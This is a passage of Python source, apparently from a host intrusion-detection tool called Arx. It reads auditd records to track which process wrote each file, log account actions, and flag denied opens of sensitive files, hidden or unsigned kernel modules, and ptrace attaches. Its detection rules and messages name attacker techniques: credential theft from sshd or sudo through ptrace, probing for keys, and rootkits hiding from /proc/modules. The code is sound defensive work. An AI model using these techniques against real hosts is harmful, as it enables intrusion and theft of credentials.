            if e and (e.group(0) in keyed or e.group(0) in set_ids):
                grouped.setdefault(e.group(0), []).append(text)
        changed, dirs = False, {}
        for event_id, records in grouped.items():
            if event_id in set_ids:
                _audit_queue(PRIVBIT_KEY, [records])
                if event_id not in keyed:
                    continue
            if keyed[event_id] in (PKG_KEY, EXEC_KEY):   # 0.1.3 (F2): only for the action log, never a finding
                rec = _pkglock_record(records) if keyed[event_id] == PKG_KEY else _exec_record(records)
                if rec is not None:
                    _queue_action(rec)
                continue
            if keyed[event_id] in _WRITER_KEYS:
                changed |= _note_writer(records, dirs)
            if keyed[event_id] == CFG_KEY:
                continue  # solo autoría: no se encola como hallazgo
            _audit_queue(keyed[event_id], [records])
        if changed:
            _writers_save()
    if state != saved:   # rc12: el mismo cursor no se reescribe (en reposo, cada barrido despertaba al gate)
        _audit_save(*state)
    return left


# ── quién escribió cada fichero vigilado (B77) ───────────────────────────────
_writers: dict[str, list[dict]] | None = None


def _writers_load() -> dict[str, list[dict]]:
    global _writers
    if _writers is None:
        data = config.read_json(config.state_dir() / WRITERS_STATE, {}) or {}
        _writers = {p: [w for w in ws if isinstance(w, dict)] for p, ws in data.items()
                    if isinstance(p, str) and isinstance(ws, list)}
    return _writers


def _writers_save() -> None:
    data = _writers_load()
    horizon = time.time() - WRITERS_TTL_S
    for p in list(data):
        data[p] = [w for w in data[p] if float(w.get("at", 0)) >= horizon][-WRITERS_PER_PATH:]
        if not data[p]:
            del data[p]
    if len(data) > WRITERS_PATHS:
        keep = sorted(data, key=lambda p: max(float(w.get("at", 0)) for w in data[p]))[-WRITERS_PATHS:]
        for p in set(data) - set(keep):
            del data[p]
    config.write_json(config.state_dir() / WRITERS_STATE, data, soft=True)


WATCHED_DIRS_MAX = 3000


def _watched_dirs() -> dict[str, list[str]]:
    """{inode: folders} of what auditd watches for its writers: the watched folders with all they hold, and the folder
    of each watched file."""
    from arx import fswalk
    out: dict[str, list[str]] = {}
    seen: set[str] = set()
    for top in (*CFG_WATCH, *IDENT_WATCH, *glob.glob("/home/*/.ssh")):
        for d in (os.path.dirname(top), *(w for w, _dirs, _files in fswalk.tree(top, WATCHED_DIRS_MAX))):
            if d in seen or len(seen) >= WATCHED_DIRS_MAX:
                continue
            seen.add(d)
            with contextlib.suppress(OSError):
                out.setdefault(str(os.stat(d).st_ino), []).append(d)
    return out


def _is_inode(path: str, st: os.stat_result, idents: set) -> bool:
    """Is that file one of the (dev, inode) of a record? The kernel writes the device of the file system, which on
    btrfs is not the one stat gives."""
    devs = {dev for dev, ino in idents if ino == str(st.st_ino)}
    if not devs or f"{os.major(st.st_dev):02x}:{os.minor(st.st_dev):02x}" in devs:
        return bool(devs)
    from arx.modules import kguard
    sb = kguard.sb_dev(path)
    return sb is not None and f"{sb >> 20:02x}:{sb & 0xfffff:02x}" in devs


def _written_path(name: str, cwd: str, paths: list[dict], dirs: dict) -> str | None:
    """The file a PATH record names. A relative name may hang from an open folder (`tar -C`, any *at call), and the
    record carries only the working directory: the folder is the one whose inode the PARENT record gives, looked for in
    the working directory and in what is watched. With no PARENT, or two that differ, the file itself has to be the
    recorded inode. None if nothing matches: then nobody is noted as its author."""
    if name.startswith("/"):
        return os.path.normpath(name)
    folder, base = os.path.split(name.rstrip("/"))
    parents = {(p.get("dev"), p.get("inode")) for p in paths if p.get("nametype") == "PARENT"
               and p.get("name", "").rstrip("/") == (folder or cwd).rstrip("/")}
    own = {(p.get("dev"), p.get("inode")) for p in paths if p.get("name") == name and p.get("nametype") not in ("PARENT", "DELETE")}

    def matches(path: str) -> bool:
        try:
            where = os.path.dirname(path)
            if parents and not _is_inode(where, os.stat(where), parents):
                return False
            return len(parents) == 1 or _is_inode(where, os.lstat(path), own)
        except (OSError, ValueError):
            return False

    if cwd.startswith("/") and matches(path := os.path.normpath(os.path.join(cwd, name))):
        return path
    if base in ("", ".", ".."):
        return None
    if not dirs:
        dirs.update(_watched_dirs())   # once per reading of the log
    where = [d for _dev, ino in parents for d in dirs.get(ino, ())] if parents else \
        [d for ds in dirs.values() for d in ds if not folder or d.endswith("/" + folder)]
    return next((path for d in where if matches(path := os.path.join(d, base))), None)


def _note_writer(records: list[str], dirs: dict | None = None) -> bool:
    """Apunta quién escribió cada ruta de un evento de auditd (SYSCALL + CWD + PATH). True si apuntó algo."""
    sc, cwd, names, at = {}, "", [], None
    kinds: dict[str, set] = {}
    inos: dict[str, str] = {}
    paths: list[dict] = []
    for line in records:
        e = _AUDIT_EVENT.search(line)
        if e and at is None:
            at = float(e.group(1))
        fields = {k: _audit_value(k, v) for k, v in _AUDIT_FIELD.findall(line)}
        if line.startswith("type=SYSCALL"):
            sc = fields
        elif line.startswith("type=CWD"):
            cwd = fields.get("cwd", "")
        elif line.startswith("type=PATH") and fields.get("name"):
            paths.append(fields)
            if fields.get("nametype") == "PARENT":
                continue
            if fields["name"] not in kinds:
                names.append(fields["name"])
            kinds.setdefault(fields["name"], set()).add(fields.get("nametype", ""))
            if fields.get("nametype") != "DELETE" and fields.get("inode"):
                inos[fields["name"]] = fields["inode"]   # 0.1.3 (F2): the exact file that was written
    if not sc or sc.get("success") != "yes":
        return False
    dirs = {} if dirs is None else dirs
    where = {name: path for name in names if (path := _written_path(name, cwd, paths, dirs))}
    if not where:
        return False
    serial = None
    for line in records:
        e = _AUDIT_EVENT.search(line)
        if e:
            serial = int(e.group(2))
            break
    who = {"at": at or time.time(), "serial": serial, "boot": _boot_id(), "exe": sc.get("exe", "?"), "comm": sc.get("comm", "?"),
           "pid": sc.get("pid", "?"), "ppid": sc.get("ppid", "?"), "uid": sc.get("uid", "?"),
           "auid": sc.get("auid", "?"), "ses": sc.get("ses", "?"), "euid": sc.get("euid", "?")}
    if who["auid"] in ("4294967295", "-1", "unset"):
        cg = _writer_cgroup(who["pid"], who["exe"])
        if cg:
            who["cg"] = cg   # 0.1.3 (F2): with no login session, its unit or container, read now (not at the sweep)
    else:
        from arx.modules import containers
        if box := containers.identify(_writer_cgroup(who["pid"], who["exe"]) or ""):
            who["box"] = box["id"]   # la sesión es la de quien arrancó el contenedor, no la de quien escribe dentro
    from arx.modules.authorwatch import same_change
    data = _writers_load()
    for name, path in where.items():
        # solo DELETE (rm, unlink, el origen de un mv): se borró, no se escribió. Un rename sobre un fichero existente
        # trae DELETE y CREATE del mismo nombre: eso es una escritura
        e = {**who, "op": "delete"} if kinds.get(name) == {"DELETE"} else {**who, "ino": inos[name]} if name in inos else who
        data[path] = [w for w in data.get(path, []) if not same_change(w, e)] + [e]
        del data[path][:-WRITERS_PER_PATH]
    return True


def _writer_cgroup(pid, exe: str) -> str | None:
    """The cgroup of the process that wrote, read as the record is read, only if that pid still runs the program the
    record names (a pid used again by another program is not it)."""
    if not str(pid).isdigit() or not exe or exe == "?":
        return None
    try:
        if os.readlink(f"/proc/{pid}/exe").removesuffix(" (deleted)") != exe:
            return None
        with open(f"/proc/{pid}/cgroup", "rb") as f:
            raw = f.read(8192)
    except OSError:
        return None
    for line in raw.split(b"\n"):
        if line.startswith(b"0::"):
            return line[3:].decode("utf-8", "replace")[:512]
    return None


_BOOT_ID: str | None = None


def _boot_id() -> str:
    """Identidad del arranque: la serie de auditd vuelve a empezar en cada uno."""
    global _BOOT_ID
    if _BOOT_ID is None:
        try:
            with open("/proc/sys/kernel/random/boot_id", newline="\n") as f:
                _BOOT_ID = f.read().strip()[:36]
        except OSError:
            _BOOT_ID = "?"
    return _BOOT_ID


def writers_of(path: str, since: float | None = None) -> list[dict]:
    """Quién escribió `path` (lo más reciente al final), desde `since` si se da. Vacío si auditd no lo vio."""
    ws = _writers_load().get(path, [])
    return [w for w in ws if since is None or float(w.get("at", 0)) >= since]


def authors_of(path: str, since: float | None = None) -> list[dict]:
    """Quién pudo escribir el contenido que hay AHORA: lo escrito después del último borrado de la ruta, sin borrados.

    Piloto C (u24 y d13): el apt hook nuevo salía «por /usr/bin/rm», la limpieza de cuatro días antes. La escritura de
    ese día no estaba (auditd había perdido las reglas) y el último de la lista era un borrado de otra vida del fichero.
    Sin autor seguro, ninguno: mejor «sin autoría» que un autor falso. Tampoco si lo último apuntado es de otro fichero o
    de antes de su último cambio (`origin.is_about`)."""
    ws = writers_of(path, since)
    last_delete = max((i for i, w in enumerate(ws) if _is_delete(w)), default=-1)
    ws = ws[last_delete + 1:]
    if ws and ws[-1].get("via") == "fanotify":
        from arx.modules import origin
        return ws if origin.is_about(ws[-1], path) else []
    return ws


def _is_delete(w: dict) -> bool:
    # lo apuntado antes de la 0.0.9.1 no trae `op`: un rm o unlink de entonces también era un borrado
    return w.get("op") == "delete" or ("op" not in w and w.get("comm") in ("rm", "unlink"))


def poll_writers() -> None:
    """Lee lo nuevo del log de auditd (y, donde no hay auditd, lo que vio authorwatch) para que la autoría esté al día
    antes de comparar ficheros."""
    try:
        _audit_poll()
        from arx.modules import authorwatch
        authorwatch.poll()
    except Exception as _err:  # noqa: BLE001 - sin autoría la integridad sigue funcionando
        vitals.swallowed("sensors.poll_writers", _err)
        pass


# ── 0.1.3 (F2): the audit records the per-account action log reads ───────────
# User-space records (sudo, su through PAM, useradd and its family, passwd, rpm) carry the loginuid and session that
# the kernel adds to every message it receives: the identity of the session that ran the tool, which the tool cannot
# choose. Only what changes something; USER_START only for su (every login and cron job also has one).
_ACTION_TYPES = ("USER_CMD", "USER_START", "ADD_USER", "DEL_USER", "USER_MGMT", "ADD_GROUP", "DEL_GROUP", "GRP_MGMT",
                 "USER_CHAUTHTOK", "CHUSER_ID", "CHGRP_ID", "ACCT_LOCK", "ACCT_UNLOCK", "SOFTWARE_UPDATE")
_ACTION_PREFIXES = tuple(f"type={t} " for t in _ACTION_TYPES)
# The user records (sudo, accounts, rpm, the dpkg lock, a changed loginuid) are few and are never thrown away: up to
# ACTION_KEEP_MAX between two sweeps, and past it they are counted. The execs from the drop folders can flood: their
# queue is bounded and what it drops is counted too. The counters go to the action log as a sealed line.
ACTION_KEEP_MAX = 200000
EXEC_QUEUE_MAX = 4000
_action_pending: collections.deque = collections.deque()
_exec_pending: collections.deque = collections.deque()
_action_lost: collections.Counter = collections.Counter()    # (kind, auid) → n


def _queue_action(rec: dict) -> None:
    if rec.get("type") == "EXEC":
        if len(_exec_pending) >= EXEC_QUEUE_MAX:
            _action_lost[("exec", rec.get("auid"))] += 1
            return
        _exec_pending.append(rec)
        return
    if len(_action_pending) >= ACTION_KEEP_MAX:
        _action_lost[("user", rec.get("auid"))] += 1
        return
    _action_pending.append(rec)


_LOGIN_KV = re.compile(r"([\w-]+)=(\"[^\"]*\"|\S+)")
SCHEDULERS = ("cron", "crond", "atd", "anacron")


def _login_record(ev: list[str]) -> dict | None:
    """A LOGIN record (with the SYSCALL of its event) the action log needs: a loginuid that was already set and is
    changed (only root can, and what that process does next is no longer the account's), or the session cron or atd
    opens for a job."""
    login = next((ln for ln in ev if ln.startswith("type=LOGIN ")), None)
    e = _AUDIT_EVENT.search(login or "")
    if not login or not e:
        return None
    f = {k: v.strip('"') for k, v in _LOGIN_KV.findall(login)}
    sc = next((ln for ln in ev if ln.startswith("type=SYSCALL")), "")
    exe = {k: _audit_value(k, v) for k, v in _AUDIT_FIELD.findall(sc)}.get("exe", "") if sc else ""
    old = f.get("old-auid", "4294967295")
    changed = old not in ("4294967295", "-1", "unset") and old != f.get("auid")
    scheduled = os.path.basename(exe) in SCHEDULERS
    if not (changed or scheduled) or f.get("res", "1") not in ("1", "success"):
        return None
    return {"type": "LOGIN", "t": float(e.group(1)), "serial": e.group(2), "pid": f.get("pid"), "uid": f.get("uid"),
            "old_auid": old, "auid": f.get("auid"), "old_ses": f.get("old-ses"), "ses": f.get("ses"), "exe": exe,
            "changed": changed, "scheduled": scheduled}


def take_action_lost() -> dict:
    """{(kind, auid): n} of what the queues dropped since the last call."""
    out = dict(_action_lost)
    _action_lost.clear()
    return out


_USER_KV = re.compile(r"""(\w+)=("(?:[^"\\]|\\.)*"|[^\s']+)""")
_USER_FIELDS = ("pid", "uid", "auid", "ses", "op", "acct", "id", "grp", "exe", "res", "cmd", "cwd", "terminal", "sw",
                "sw_type", "root_dir")
_USER_HEX = ("cmd", "acct", "cwd", "grp", "exe")


def _user_value(key: str, value: str) -> str:
    if value.startswith('"'):
        return value[1:-1]
    if key in _USER_HEX and len(value) % 2 == 0 and re.fullmatch(r"(?:[0-9A-F]{2})+", value):
        try:
            return bytes.fromhex(value).decode("utf-8", "replace")
        except ValueError:
            return value
    return value


def _user_record(text: str) -> dict | None:
    """One user-space audit record, as {type, t, serial, and its fields}; None if it is not one the log needs."""
    e = _AUDIT_EVENT.search(text)
    if not e:
        return None
    typ = text[5:text.find(" ")]
    body = text.split("\x1d", 1)[0]
    head, _sep, inner = body.partition(" msg='")
    inner = inner.rsplit("'", 1)[0]
    fields: dict = {}
    for k, v in _USER_KV.findall(head) + _USER_KV.findall(inner):
        if k in _USER_FIELDS and k not in fields:
            fields[k] = _user_value(k, v)
    if typ == "USER_START" and os.path.basename(fields.get("exe", "")) != "su":
        return None
    if typ == "SOFTWARE_UPDATE" and (fields.get("sw_type") != "rpm" or fields.get("root_dir") != "/"):
        return None
    return {"type": typ, "t": float(e.group(1)), "serial": e.group(2), **fields}


def _pkglock_record(records: list[str]) -> dict | None:
    """The package manager opened its lock: who (the SYSCALL record of that open)."""
    for line in records:
        if line.startswith("type=SYSCALL"):
            f = {k: _audit_value(k, v) for k, v in _AUDIT_FIELD.findall(line)}
            e = _AUDIT_EVENT.search(line)
            if f.get("success") != "yes" or not e:
                return None
            return {"type": "PKGLOCK", "t": float(e.group(1)), "serial": e.group(2),
                    **{k: f.get(k) for k in ("pid", "ppid", "uid", "euid", "auid", "ses", "exe", "comm")}}
    return None


def _exec_record(records: list[str]) -> dict | None:
    """An exec from a drop folder by a login session: who (the SYSCALL record), the exact file (its PATH record) and
    the first arguments (EXECVE)."""
    sc, path, args = None, None, []
    for line in records:
        f = {k: _audit_value(k, v) for k, v in _AUDIT_FIELD.findall(line)}
        if line.startswith("type=SYSCALL"):
            sc = (line, f)
        elif line.startswith("type=PATH") and path is None and f.get("name") and f.get("nametype") == "NORMAL":
            path = f
        elif line.startswith("type=EXECVE"):
            args = [_user_value("cmd", f[f"a{i}"]) for i in range(min(8, int(f.get("argc") or 0))) if f"a{i}" in f]
    if sc is None or path is None or sc[1].get("success") != "yes":
        return None
    e = _AUDIT_EVENT.search(sc[0])
    if not e:
        return None
    f = sc[1]
    name = path["name"]
    if not name.startswith("/"):
        cwd = next((_audit_value("cwd", m) for line in records if line.startswith("type=CWD")
                    for k, m in _AUDIT_FIELD.findall(line) if k == "cwd"), "")
        name = os.path.normpath(os.path.join(cwd or "/", name))
    return {"type": "EXEC", "t": float(e.group(1)), "serial": e.group(2), "path": name, "inode": path.get("inode"),
            "dev": path.get("dev"), "args": args, **{k: f.get(k) for k in ("pid", "ppid", "uid", "euid", "auid", "ses",
                                                                             "exe", "comm")}}


def take_action_records() -> list[dict]:
    """What the action log has not read yet (after `poll_writers`): the user records first, then the execs."""
    out = list(_action_pending) + list(_exec_pending)
    _action_pending.clear()
    _exec_pending.clear()
    return out


def _audit_new(key: str) -> list[list[str]]:
    """Eventos nuevos (cada uno, sus registros crudos) de una clave de Arx."""
    _audit_poll()
    return _audit_pending.pop(key, [])


def _audit_text(events: list[list[str]]) -> list[str]:
    """Una línea legible por evento: la de `ausearch --format text` (lee los registros por stdin); sin él, un
    resumen de los campos. Un `fchown`/`fchmod` sobre un descriptor trae `name=(null)`: se pone el fichero que el
    inodo era cuando se abrió, si se sabe."""
    if not events:
        return []
    return [_named(line, ev) for line, ev in zip(_audit_text_raw(events), events)]


def _named(line: str, ev: list[str]) -> str:
    if "(null)" not in line:
        return line
    from arx.modules import pkgtx  # perezoso: pkgtx importa este módulo
    names = pkgtx.file_names(ev)
    return re.sub(r"\S*\(null\)", lambda m: names[0], line, count=1) if names else line


def _audit_text_raw(events: list[list[str]]) -> list[str]:
    if runcmd.tool("ausearch"):
        try:
            r = runcmd.run(["ausearch", "--format", "text"], input="".join(l + "\n" for ev in events for l in ev),
                               capture_output=True, text=True, timeout=15)
            out = [l.strip() for l in textlines(r.stdout) if l.strip()]
            if r.returncode == 0 and len(out) == len(events):
                return out
        except (OSError, subprocess.TimeoutExpired):
            pass
    summary = []
    for ev in events:
        sc, name = {}, "?"
        for line in ev:
            fields = {k: _audit_value(k, v) for k, v in _AUDIT_FIELD.findall(line)}
            if line.startswith("type=SYSCALL"):
                sc = fields
            elif line.startswith("type=PATH") and name == "?" and fields.get("name") \
                    and fields.get("nametype") != "PARENT":
                name = fields["name"]
        summary.append(f"{sc.get('exe', '?')} (pid {sc.get('pid', '?')}, uid {sc.get('uid', '?')}, "
                       f"success={sc.get('success', '?')}) {name}")
    return summary


_AUDIT_FIELD = re.compile(r'(\w+)=("[^"]*"|\S+)')
_AUDIT_SERIAL = re.compile(r"msg=audit\([\d.]+:(\d+)\)")
_AUDIT_OPID = re.compile(r"\bopid=(\d{1,10})\b")


_AUDIT_HEX_FIELDS = {"name", "cwd", "exe", "comm", "proctitle"}


def _audit_value(key: str, value: str) -> str:
    """auditd cita los valores normales y codifica en hexadecimal, solo en campos de texto (rutas, nombres),
    los que llevan espacios o bytes raros. Un pid o un uid son números: nunca se decodifican."""
    if value.startswith('"'):
        return value.strip('"')
    if key in _AUDIT_HEX_FIELDS and len(value) % 2 == 0 and re.fullmatch(r"(?:[0-9A-F]{2})+", value):
        try:
            return os.fsdecode(bytes.fromhex(value))   # los bytes del nombre, sin perder ninguno (fsname.shown al enseñarlo)
        except ValueError:
            return value
    return value


def _unit_of_pid(pid: str) -> str | None:
    try:
        with open(f"/proc/{int(pid)}/cgroup", encoding="utf-8", newline="\n") as f:
            for line in f:
                if line.startswith("0::"):
                    last = line.strip()[3:].rsplit("/", 1)[-1]
                    return last if last.endswith(".service") else None
    except (OSError, ValueError):
        return None
    return None


_AUDIT_TIME = re.compile(r"msg=audit\(([\d.]+):\d+\)")


def _start_ticks(pid) -> int | None:
    """El inicio del proceso en ticks desde el arranque (/proc/<pid>/stat), o None si no está."""
    try:
        with open(f"/proc/{int(pid)}/stat", encoding="ascii", errors="replace", newline="\n") as f:
            return int(f.read().rsplit(")", 1)[1].split()[19])
    except (OSError, ValueError, IndexError, TypeError):
        return None


def _started_epoch(ticks: int) -> float | None:
    try:
        with open("/proc/stat", encoding="ascii", newline="\n") as f:
            btime = next(int(line.split()[1]) for line in f if line.startswith("btime "))
        return btime + ticks / os.sysconf("SC_CLK_TCK")
    except (OSError, StopIteration, ValueError, IndexError, AttributeError):
        return None


def _unit_of_event(pid, at: float | None) -> str | None:
    """La unidad del proceso de un registro de auditoría, solo si su pid sigue siendo ese proceso: el registro se lee
    en el barrido (segundos o minutos después) y su pid puede ser ya de otro. Como en execwatch, el inicio en ticks
    antes y después de leer, y que empezara antes del evento; si su pid es ya de otro, ninguna unidad (no la de otro)."""
    first = _start_ticks(pid)
    if first is not None and at is not None:
        born = _started_epoch(first)
        if born is not None and born > at + 1:
            return None            # el proceso de ahora con ese pid empezó después del evento: es otro
    unit = _unit_of_pid(pid)
    if first is not None and _start_ticks(pid) != first:
        return None                # se reutilizó mientras se leía
    return unit


def read_denied_opens(lines: list[str] | None = None) -> list[dict]:
    """Intentos DENEGADOS de abrir un fichero sensible (B50): fanotify no los ve; auditd sí."""
    import pwd
    lines = [line for ev in _audit_new(DENIED_KEY) for line in ev] if lines is None else lines
    events: dict[str, dict] = {}
    for line in lines:
        m = _AUDIT_SERIAL.search(line)
        if not m:
            continue
        rec = events.setdefault(m.group(1), {"syscall": None, "names": [], "cwd": "", "at": None})
        fields = {k: _audit_value(k, v) for k, v in _AUDIT_FIELD.findall(line)}
        if line.startswith("type=SYSCALL"):
            rec["syscall"] = fields
            t = _AUDIT_TIME.search(line)
            rec["at"] = float(t.group(1)) if t else None
        elif line.startswith("type=PATH") and fields.get("name"):
            rec["names"].append(fields["name"])
        elif line.startswith("type=CWD"):
            rec["cwd"] = fields.get("cwd", "")
    out = []
    for rec in events.values():
        sc = rec["syscall"]
        # root no es la señal (puede leerlo todo), lo permitido ya lo cuenta fanotify, y una sesión de login (auid
        # puesto: un admin que olvidó sudo) no cuenta, como en filewatch: solo servicios y lo que lanzan
        if not sc or sc.get("success") != "no" or sc.get("uid") in (None, "0") \
                or sc.get("auid", "4294967295") not in ("4294967295", "-1"):
            continue
        name = rec["names"][0] if rec["names"] else "?"
        path = name if name.startswith("/") or not rec["cwd"] else os.path.join(rec["cwd"], name)
        uid, pid, exe = sc.get("uid", "?"), sc.get("pid", "?"), sc.get("exe", "?")
        try:
            who = pwd.getpwuid(int(uid)).pw_name
        except (KeyError, ValueError):
            who = f"uid {uid}"
        unit = _unit_of_event(pid, rec["at"])
        out.append({
            "sev": "high", "kind": "sensitive_denied",
            "detail": tr("{who} tried to open {file} and the kernel denied it ({exe}, pid {pid}{unit})",
                         who=who, file=path, exe=exe, pid=pid, unit=f", {unit}" if unit else ""),
            "why": tr("a process reaching for passwords or keys it may not read is what an intruder probing "
                      "the host does; the kernel stopped it, Arx tells you"),
            "target": {"pid": int(pid) if str(pid).isdigit() else None, "exe": exe, "file": path, "uid": uid,
                       **({"unit": unit} if unit else {})},
            "fp_key": f"sensitive_denied|{exe}|{path}|{uid}"})
    return out[-MAX_EVENTS:]


# ── módulos del kernel (W6, 0.1.0) ───────────────────────────────────────────
# El núcleo carga módulos de la distribución bajo demanda (el propio nftables de Arx lo hace): uno nuevo y firmado es
# leve. Un rootkit de kernel es un módulo fuera de árbol o sin firmar (taint O/E/F), y suele esconderse de
# /proc/modules dejando rastro en /sys/module: eso es crítico. Un módulo en el kernel no se contiene desde fuera.
_TAINT_BAD = set("OEF")   # fuera de árbol, sin firmar, cargado a la fuerza


def _in_a_container(cg: str, pid: int | None = None) -> bool:
    """¿Contenedor de verdad? Con el pid, un nombre de cgroup en un subárbol delegado no basta (containers.verify)."""
    from arx.modules import containers
    box = containers.identify(cg)
    return (containers.verify(pid, box) if box and isinstance(pid, int) else box) is not None


def kernel_modules(proc_root: str = "/proc") -> dict[str, str] | None:
    """{módulo: marcas de taint} de /proc/modules; None si no se puede leer."""
    text = _read_text(f"{proc_root}/modules")
    if not text:
        return None
    out = {}
    for line in textlines(text):
        f = line.split()
        if not f:
            continue
        flags = f[-1][1:-1] if f[-1].startswith("(") and f[-1].endswith(")") else ""
        out[f[0]] = flags
    return out


def hidden_modules(loaded: dict, sys_root: str = "/sys") -> list[str]:
    """Módulos cargables vivos en /sys/module que no están en /proc/modules: se están escondiendo."""
    try:
        names = os.listdir(f"{sys_root}/module")
    except OSError:
        return []
    out = []
    for name in names:
        if name in loaded:
            continue
        if _read_text(f"{sys_root}/module/{name}/initstate").strip() == "live":
            out.append(name)
    return sorted(out)


_NETFILTER = ("nft_", "nf_", "nfnetlink", "nf_tables")
# H16 (campo rc3): lo que el núcleo carga a demanda cuando el propio Arx pregunta por sus sockets (sock_diag: ctrescape
# por AF_UNIX; flowwatch y rootcheck por TCP; rawsock por AF_PACKET). Del árbol y firmado, como los de netfilter: no es un módulo nuevo del
# sistema vigilado. Uno de fuera del árbol o sin firma con ese nombre sigue siendo crítico.
ARX_AUTOLOADED = frozenset({"unix_diag", "inet_diag", "tcp_diag", "af_packet_diag", "sock_diag"})


def detect_kernel_modules(known=(), proc_root: str = "/proc", sys_root: str = "/sys",
                          check_hidden: bool = True) -> list[dict]:
    loaded = kernel_modules(proc_root)
    if loaded is None:
        return []
    from arx.modules import kdoors
    known = set(known or ())
    out = []
    for name, flags in sorted(loaded.items()):
        if name in known or (kdoors.told(name) and not set(flags) & _TAINT_BAD):   # ya contado, con quién lo pidió
            continue
        if (name.startswith(_NETFILTER) or name in ARX_AUTOLOADED) and not set(flags) & _TAINT_BAD:
            # netfilter del propio árbol, firmado: lo carga cualquier regla de nftables a demanda (las de Arx, las de
            # firewalld). Uno fuera de árbol o sin firmar con ese nombre sigue siendo crítico (Rocky 9)
            continue
        bad = sorted(set(flags) & _TAINT_BAD)
        out.append({
            "sev": "crit" if bad else "low", "kind": "kernel_module_new",
            "detail": (tr("new kernel module {name}, out of tree or unsigned (taint {flags})", name=name, flags=flags)
                       if bad else tr("new kernel module loaded: {name}", name=name)),
            "why": (tr("a kernel rootkit is exactly this: a module that is not from your distribution") if bad else
                    tr("the kernel loads modules of your distribution on demand: usually a new feature in use")),
            "target": {"module": name, "taint": flags}, "set": "kernel_modules", "item": name,
            "fp_key": f"kernel_module_new|{name}"})
    if check_hidden:
        hidden = hidden_modules(loaded, sys_root)
        if hidden:  # uno que terminó de cargarse entre las dos lecturas no se esconde: se mira otra vez la lista
            again = kernel_modules(proc_root) or {}
            hidden = [n for n in hidden if n not in again]
        for name in hidden:
            out.append({
                "sev": "crit", "kind": "kernel_module_hidden",
                "detail": tr("kernel module {name} is loaded but hidden from the module list", name=name),
                "why": tr("hiding a module from /proc/modules is what kernel rootkits do: treat the server as "
                          "compromised and reinstall it"),
                "target": {"module": name}, "fp_key": f"kernel_module_hidden|{name}"})
    return out


def read_ptrace_events(lines: list[str] | None = None) -> list[dict]:
    """W3: quién se enganchó a qué proceso. Gravedad por la víctima y el contexto:
    · víctima sshd, sudo, su, un agente de claves, logind, polkit o el propio Arx → crit (robo de credenciales);
    · quien se engancha es un servicio o vive en un contenedor → high;
    · un hijo de quien se engancha (`strace orden`, `gdb programa`) → info, también desde un servicio: ya era suyo;
    · un depurador (gdb, strace…) en una sesión de login → info (alguien depurando);
    · lo demás → med."""
    from arx.modules import kcover, privwatch, procring
    lines = [line for ev in _audit_new(PTRACE_KEY) for line in ev] if lines is None else lines
    out, seen = [], set()
    whose = {}      # evento → el proceso al que se engancharon, con su número de fuera de los contenedores (a1 es el que ve quien llama)
    for line in lines:
        if line.startswith("type=OBJ_PID") and (serial := _AUDIT_SERIAL.search(line)) and (pid := _AUDIT_OPID.search(line)):
            whose[serial.group(1)] = int(pid.group(1))
    for line in lines:
        if not line.startswith("type=SYSCALL"):
            continue
        f = {k: _audit_value(k, v) for k, v in _AUDIT_FIELD.findall(line)}
        if f.get("success") != "yes":
            continue  # el kernel lo negó (Yama, permisos): nadie leyó nada
        serial = _AUDIT_SERIAL.search(line)
        known = whose.get(serial.group(1)) if serial else None
        try:
            victim = known if known is not None else int(f.get("a1", ""), 16)
        except ValueError:
            continue
        tracer, exe = f.get("pid", "?"), f.get("exe", "?")
        target_exe = ""
        try:
            target_exe = os.readlink(f"/proc/{victim}/exe").removesuffix(" (deleted)")
        except OSError:
            pass
        tname, vname = os.path.basename(exe), os.path.basename(target_exe)
        cg = _proc_cgroup(int(tracer)) if str(tracer).isdigit() else ""
        own, was = procring.attached(int(tracer), kcover._audit_time([line]), known) if str(tracer).isdigit() else (False, "")
        cg = cg or was                                   # ya ha salido: donde vivía al engancharse
        login = f.get("auid", "4294967295") not in ("4294967295", "-1")
        quiet = False
        if _PTRACE_SENSITIVE.match(vname):
            # 0.1.2 · cobertura-kernel (bloque 7, O10; tercera ronda, O-N3): la misma gravedad que el conector y el
            # núcleo para el mismo acto: una sesión de administración, informativo (el `sudo strace -p sshd` de un
            # admin ya no es crítico por aquí); un servicio de paquete (EDR, KernelCare/libcare, CRIU), alto sin
            # suspender; de fuera de un paquete o desde un sitio temporal, crítico
            own = False
            auid = int(f["auid"]) if login and str(f.get("auid", "")).isdigit() else None
            # la sesión de quien tiene ahora ese número solo si aún es quien se enganchó (kcover._audit_actor)
            actor = kcover._audit_actor(int(tracer), exe, kcover._audit_time([line])) if str(tracer).isdigit() else None
            sev = privwatch.memory_sev(auid, exe, actor)
            quiet = sev != "crit" and auid is None
        elif own:
            sev = "info"
        elif (str(tracer).isdigit() and _in_a_container(cg, int(tracer))) or \
                (cg.startswith(("system.slice/", "arx.slice/")) and cg.endswith(".service")):
            sev = "high"
        elif login and _PTRACE_DEBUGGERS.match(tname):
            sev = "info"
        else:
            sev = "med"
        key = (exe, target_exe or str(victim), own)
        if key in seen:
            continue
        seen.add(key)
        out.append({
            "sev": sev, "kind": "ptrace_attach",
            "detail": tr("{exe} (pid {pid}) attached to {victim} (pid {vpid}) and can read its memory",
                         exe=exe, pid=tracer, victim=target_exe or "?", vpid=victim) + (tr(" · its own child") if own else ""),
            "why": tr("attaching to another process reads or changes its memory: it is how passwords are stolen "
                      "from sshd or sudo and how code is injected into a service"),
            "target": {"pid": int(tracer) if str(tracer).isdigit() else None, "exe": exe, "victim_pid": victim,
                       "victim_exe": target_exe, "uid": f.get("uid"), **({"service_packaged": True} if quiet else {}),
                       # 02-H3: contra sshd, sudo, un agente de claves…: la prueba que el operador puede citar
                       **({"rule": "sensitive_victim"} if _PTRACE_SENSITIVE.match(vname) else {})},
            "fp_key": f"ptrace_attach|{exe}|{target_exe or victim}" + ("|own" if own else "")})
    return out[-MAX_EVENTS:]


_AUDIT_VERB = re.compile(r"\b(?:successfully|unsuccessfully|failed to) ([a-z][a-z-]+)")


def _nothing_there(ev: list[str]) -> bool:
    """Una llamada que falló porque no existía lo que tocaba (ENOENT): no cambió nada. Piloto A: `rm -f` de un
    fichero de /etc/sudoers.d que no existía salía high («root intentó borrar sudoers.d sin éxito»). Un fallo por
    permisos (EPERM de un fichero inmutable, EACCES) sí cuenta."""
    for line in ev:
        if line.startswith("type=SYSCALL"):
            f = {k: _audit_value(k, v) for k, v in _AUDIT_FIELD.findall(line)}
            return f.get("success") == "no" and f.get("exit") in ("-2", "ENOENT")
    return False


def _own_identity_write(ev: list[str]) -> bool:
    from arx.modules import response
    sc = next(({k: _audit_value(k, v) for k, v in _AUDIT_FIELD.findall(line)} for line in ev
               if line.startswith("type=SYSCALL")), None)
    if not sc:
        return False
